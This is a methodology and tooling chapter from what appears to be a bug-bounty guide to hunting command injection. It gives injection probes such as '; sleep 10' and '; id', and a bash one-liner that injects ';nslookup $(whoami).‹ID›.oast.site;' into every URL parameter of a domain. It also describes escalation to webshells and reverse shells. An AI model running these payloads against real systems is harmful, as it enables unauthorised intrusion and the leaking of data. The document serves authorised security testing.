# Methodology & Tooling

A repeatable end-to-end workflow for hunting command injection (and argument
injection) at scale, plus the tools that make each step fast. Works for a single app
or a wide bug-bounty scope.

Legend: `‹…›` placeholder · `⚑` gotcha · `★` high-signal.

---

## End-to-end workflow

### 1. Map the attack surface
- Proxy everything through **Burp** (or Caido/ZAP). Browse the whole app logged-in and
  logged-out; let proxy history build.
- **Crawl & collect params:** `katana`, `gau`, `waybackurls`, `hakrawler`,
  `paramspider`, `arjun`/`x8` for hidden params.
- **Flag "shell-out" features** (`02`): host/IP/URL fields, ping/traceroute/DNS,
  file converters & thumbnailers (ImageMagick/Ghostscript/ffmpeg/exiftool), PDF/report
  export, archive/backup, "clone from git", webhook test, SNMP/NTP/syslog config on
  appliances. These rank far above generic reflected params.
- **Enumerate every input that could reach a command:** query/body/JSON/XML fields,
  **filenames & upload metadata (EXIF)**, headers (`User-Agent`/`Referer`/
  `X-Forwarded-*` → logs/cron), cookies, path segments.

### 2. Classify the sink
- **Metacharacter vs argument** (`01`, `07`): send a separator probe (`;`,`|`,`` ` ``)
  *and* a leading-dash probe (`--version`,`-x`). Different behaviour from the dash
  probe = argument-injection candidate even if separators are inert.
- Fingerprint the **shell/OS** (`04` §2): `uname`/`ver`, or a dialect-specific `ping`
  delay when blind.

### 3. Probe (assume blind)
- Prepare the **blind oracle first** so a "nothing happened" response still informs
  you: `; sleep 10` vs `; sleep 0`, and `; nslookup ‹ID›.oast.site`.
- One metacharacter at a time (`03` §A1) to learn the filter without a WAF ban.
- Try in-band (`; id`) only after; don't assume output comes back.

### 4. Break out + bypass
- Pick the separator/breakout for the context (`04`); handle quotes (`04` §3).
- If spaces/keywords/slashes are filtered, climb the ladder (`05`): `${IFS}`, brace,
  wildcard, `base64|sh`, char-construction.
- If it's an argv sink, go option-smuggling (`07`); check for `--`.

### 5. Confirm, then weaponize + escalate
- Confirm with timing/OAST (`06`); prove execution with a non-fakeable compute (`03`
  §A2) or a collaborator hit.
- Escalate to the highest safe rung (`08`): read a benign file → webshell → reverse
  shell → privesc. State the demonstrated impact.

### 6. Document
- Minimal reproducible PoC, exact request/response or collaborator screenshot, shell/OS
  and bypass used, impact, remediation (`08` checklist).

---

## Tools

### Proxies / manual
- **Burp Suite** — Repeater, **Intruder/Turbo Intruder** (grep-by-response-time for
  blind time oracles, grep-by-length for boolean), **Collaborator** (OAST DNS/HTTP),
  match/replace to inject headers/UA. The core of manual CI work.
- **Caido** — fast modern alternative; good automation.
- **ZAP** — free; fuzzer + active-scan command-injection rules.

### Automated command-injection
- **commix** ★ (`commixproject/commix`) — purpose-built CI scanner/exploiter: classic,
  eval-based, time-based, file-based, and **OOB** techniques; `--technique=t` (time),
  `--os-cmd=…`, `--all`; can drop to a pseudo-terminal. The go-to for confirming and
  dumping blind CI.
  ```
  commix -u 'https://t/ping?host=FUZZ' --level=3
  commix -u 'https://t/' --data='host=127.0.0.1' -p host --technique=t
  ```
- **Nuclei** — templated checks for known CI/argument-injection CVEs (ImageMagick,
  Ghostscript, exiftool, Shellshock, device panels) and OAST-based generic templates.
- **tplmap** — adjacent (SSTI→RCE) when a template engine is the real sink.
- **sqlmap `--os-shell`** — when CI is reachable *through* a SQLi (stacked/`xp_cmdshell`).

### OAST / blind infrastructure
- **Burp Collaborator** — unique DNS/HTTP/SMTP subdomains; best with Intruder.
- **interactsh** ★ (`projectdiscovery/interactsh`, `interactsh-client`) — free,
  self-hostable OAST; ideal for CLI/CI and second-order canaries.
- Self-hosted DNS logger / `dnsbin` / a simple `python3 -m http.server` for HTTP exfil.

### Recon / param discovery
- `katana`, `hakrawler`, `gospider` (crawl); `gau`, `waybackurls` (historical URLs).
- `paramspider`, `arjun`, `x8` (param discovery); `qsreplace`, `unfurl`, `uro` (manip/dedupe).
- `gf` patterns (e.g. an `rce`/`cmdi` gf pattern) to bucket likely sinks.

### Payload / technique references
- [PortSwigger OS command injection](https://portswigger.net/web-security/os-command-injection) (+ labs).
- [PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
  and [Argument Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/Argument%20Injection/).
- [HackTricks — bypass bash restrictions](https://book.hacktricks.wiki/en/linux-hardening/bypass-bash-restrictions/index.html).
- [GTFOBins](https://gtfobins.github.io/) ★ — per-binary command/file-read/file-write
  capabilities; the lookup table for argument injection and post-exec privesc.
- [revshells.com](https://www.revshells.com/) — generate reverse shells for any
  LHOST/LPORT/shell; [PentestMonkey cheat sheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet).

### CVE / file-sink exploit checks (upload a crafted file, `02` §4)
- ImageMagick ImageTragick (CVE-2016-3714) & policy.xml checks; Ghostscript
  (CVE-2023-36664 `%pipe%`, CVE-2018-16509); exiftool (CVE-2021-22204); Shellshock
  (CVE-2014-6271). Nuclei + manual crafted uploads.

---

## Scaling across a wide scope (bug bounty)

```
subdomains → live hosts → crawl + historical URLs → extract params + find upload/convert features
   → bucket params by "does the app DO something with this?" (host/url/file/convert)
   → inject a blind OAST canary everywhere (params, filenames, UA/Referer, stored fields)
        e.g. ; nslookup ‹loc›.‹ID›.oast.site   (unique label per location)
   → watch collaborator/interactsh for hits (incl. delayed = second-order)
   → on any hit: manual shell/OS fingerprint → minimal confirm → escalate
   → run commix on the promising params for confirmation + extraction
```

Example glue (safe, OAST-canary spray — replace with your collaborator):
```bash
gau ‹domain› | uro | grep '=' \
  | qsreplace ';nslookup $(whoami).‹ID›.oast.site;' \
  | while read u; do curl -sk "$u" >/dev/null; done
# then watch your collaborator; a DNS hit identifies the vulnerable URL/param.
```

**Blind everywhere:** append an OAST payload to headers (`User-Agent`, `Referer`,
`X-Forwarded-For`) and to every free-text/stored field across the scope; let it
marinate for second-order fires. Use a **unique label per field** so a hit tells you
exactly what's vulnerable.

> ⚑ A scanner/polyglot hit or a single OAST ping is a *lead*, not a report. Manually
> fingerprint the shell, reproduce with a minimal payload, and demonstrate impact
> before filing. Keep all activity in scope, use your own OAST/listeners, respect rate
> limits and out-of-scope lists, and don't exfiltrate real data to "prove" it.
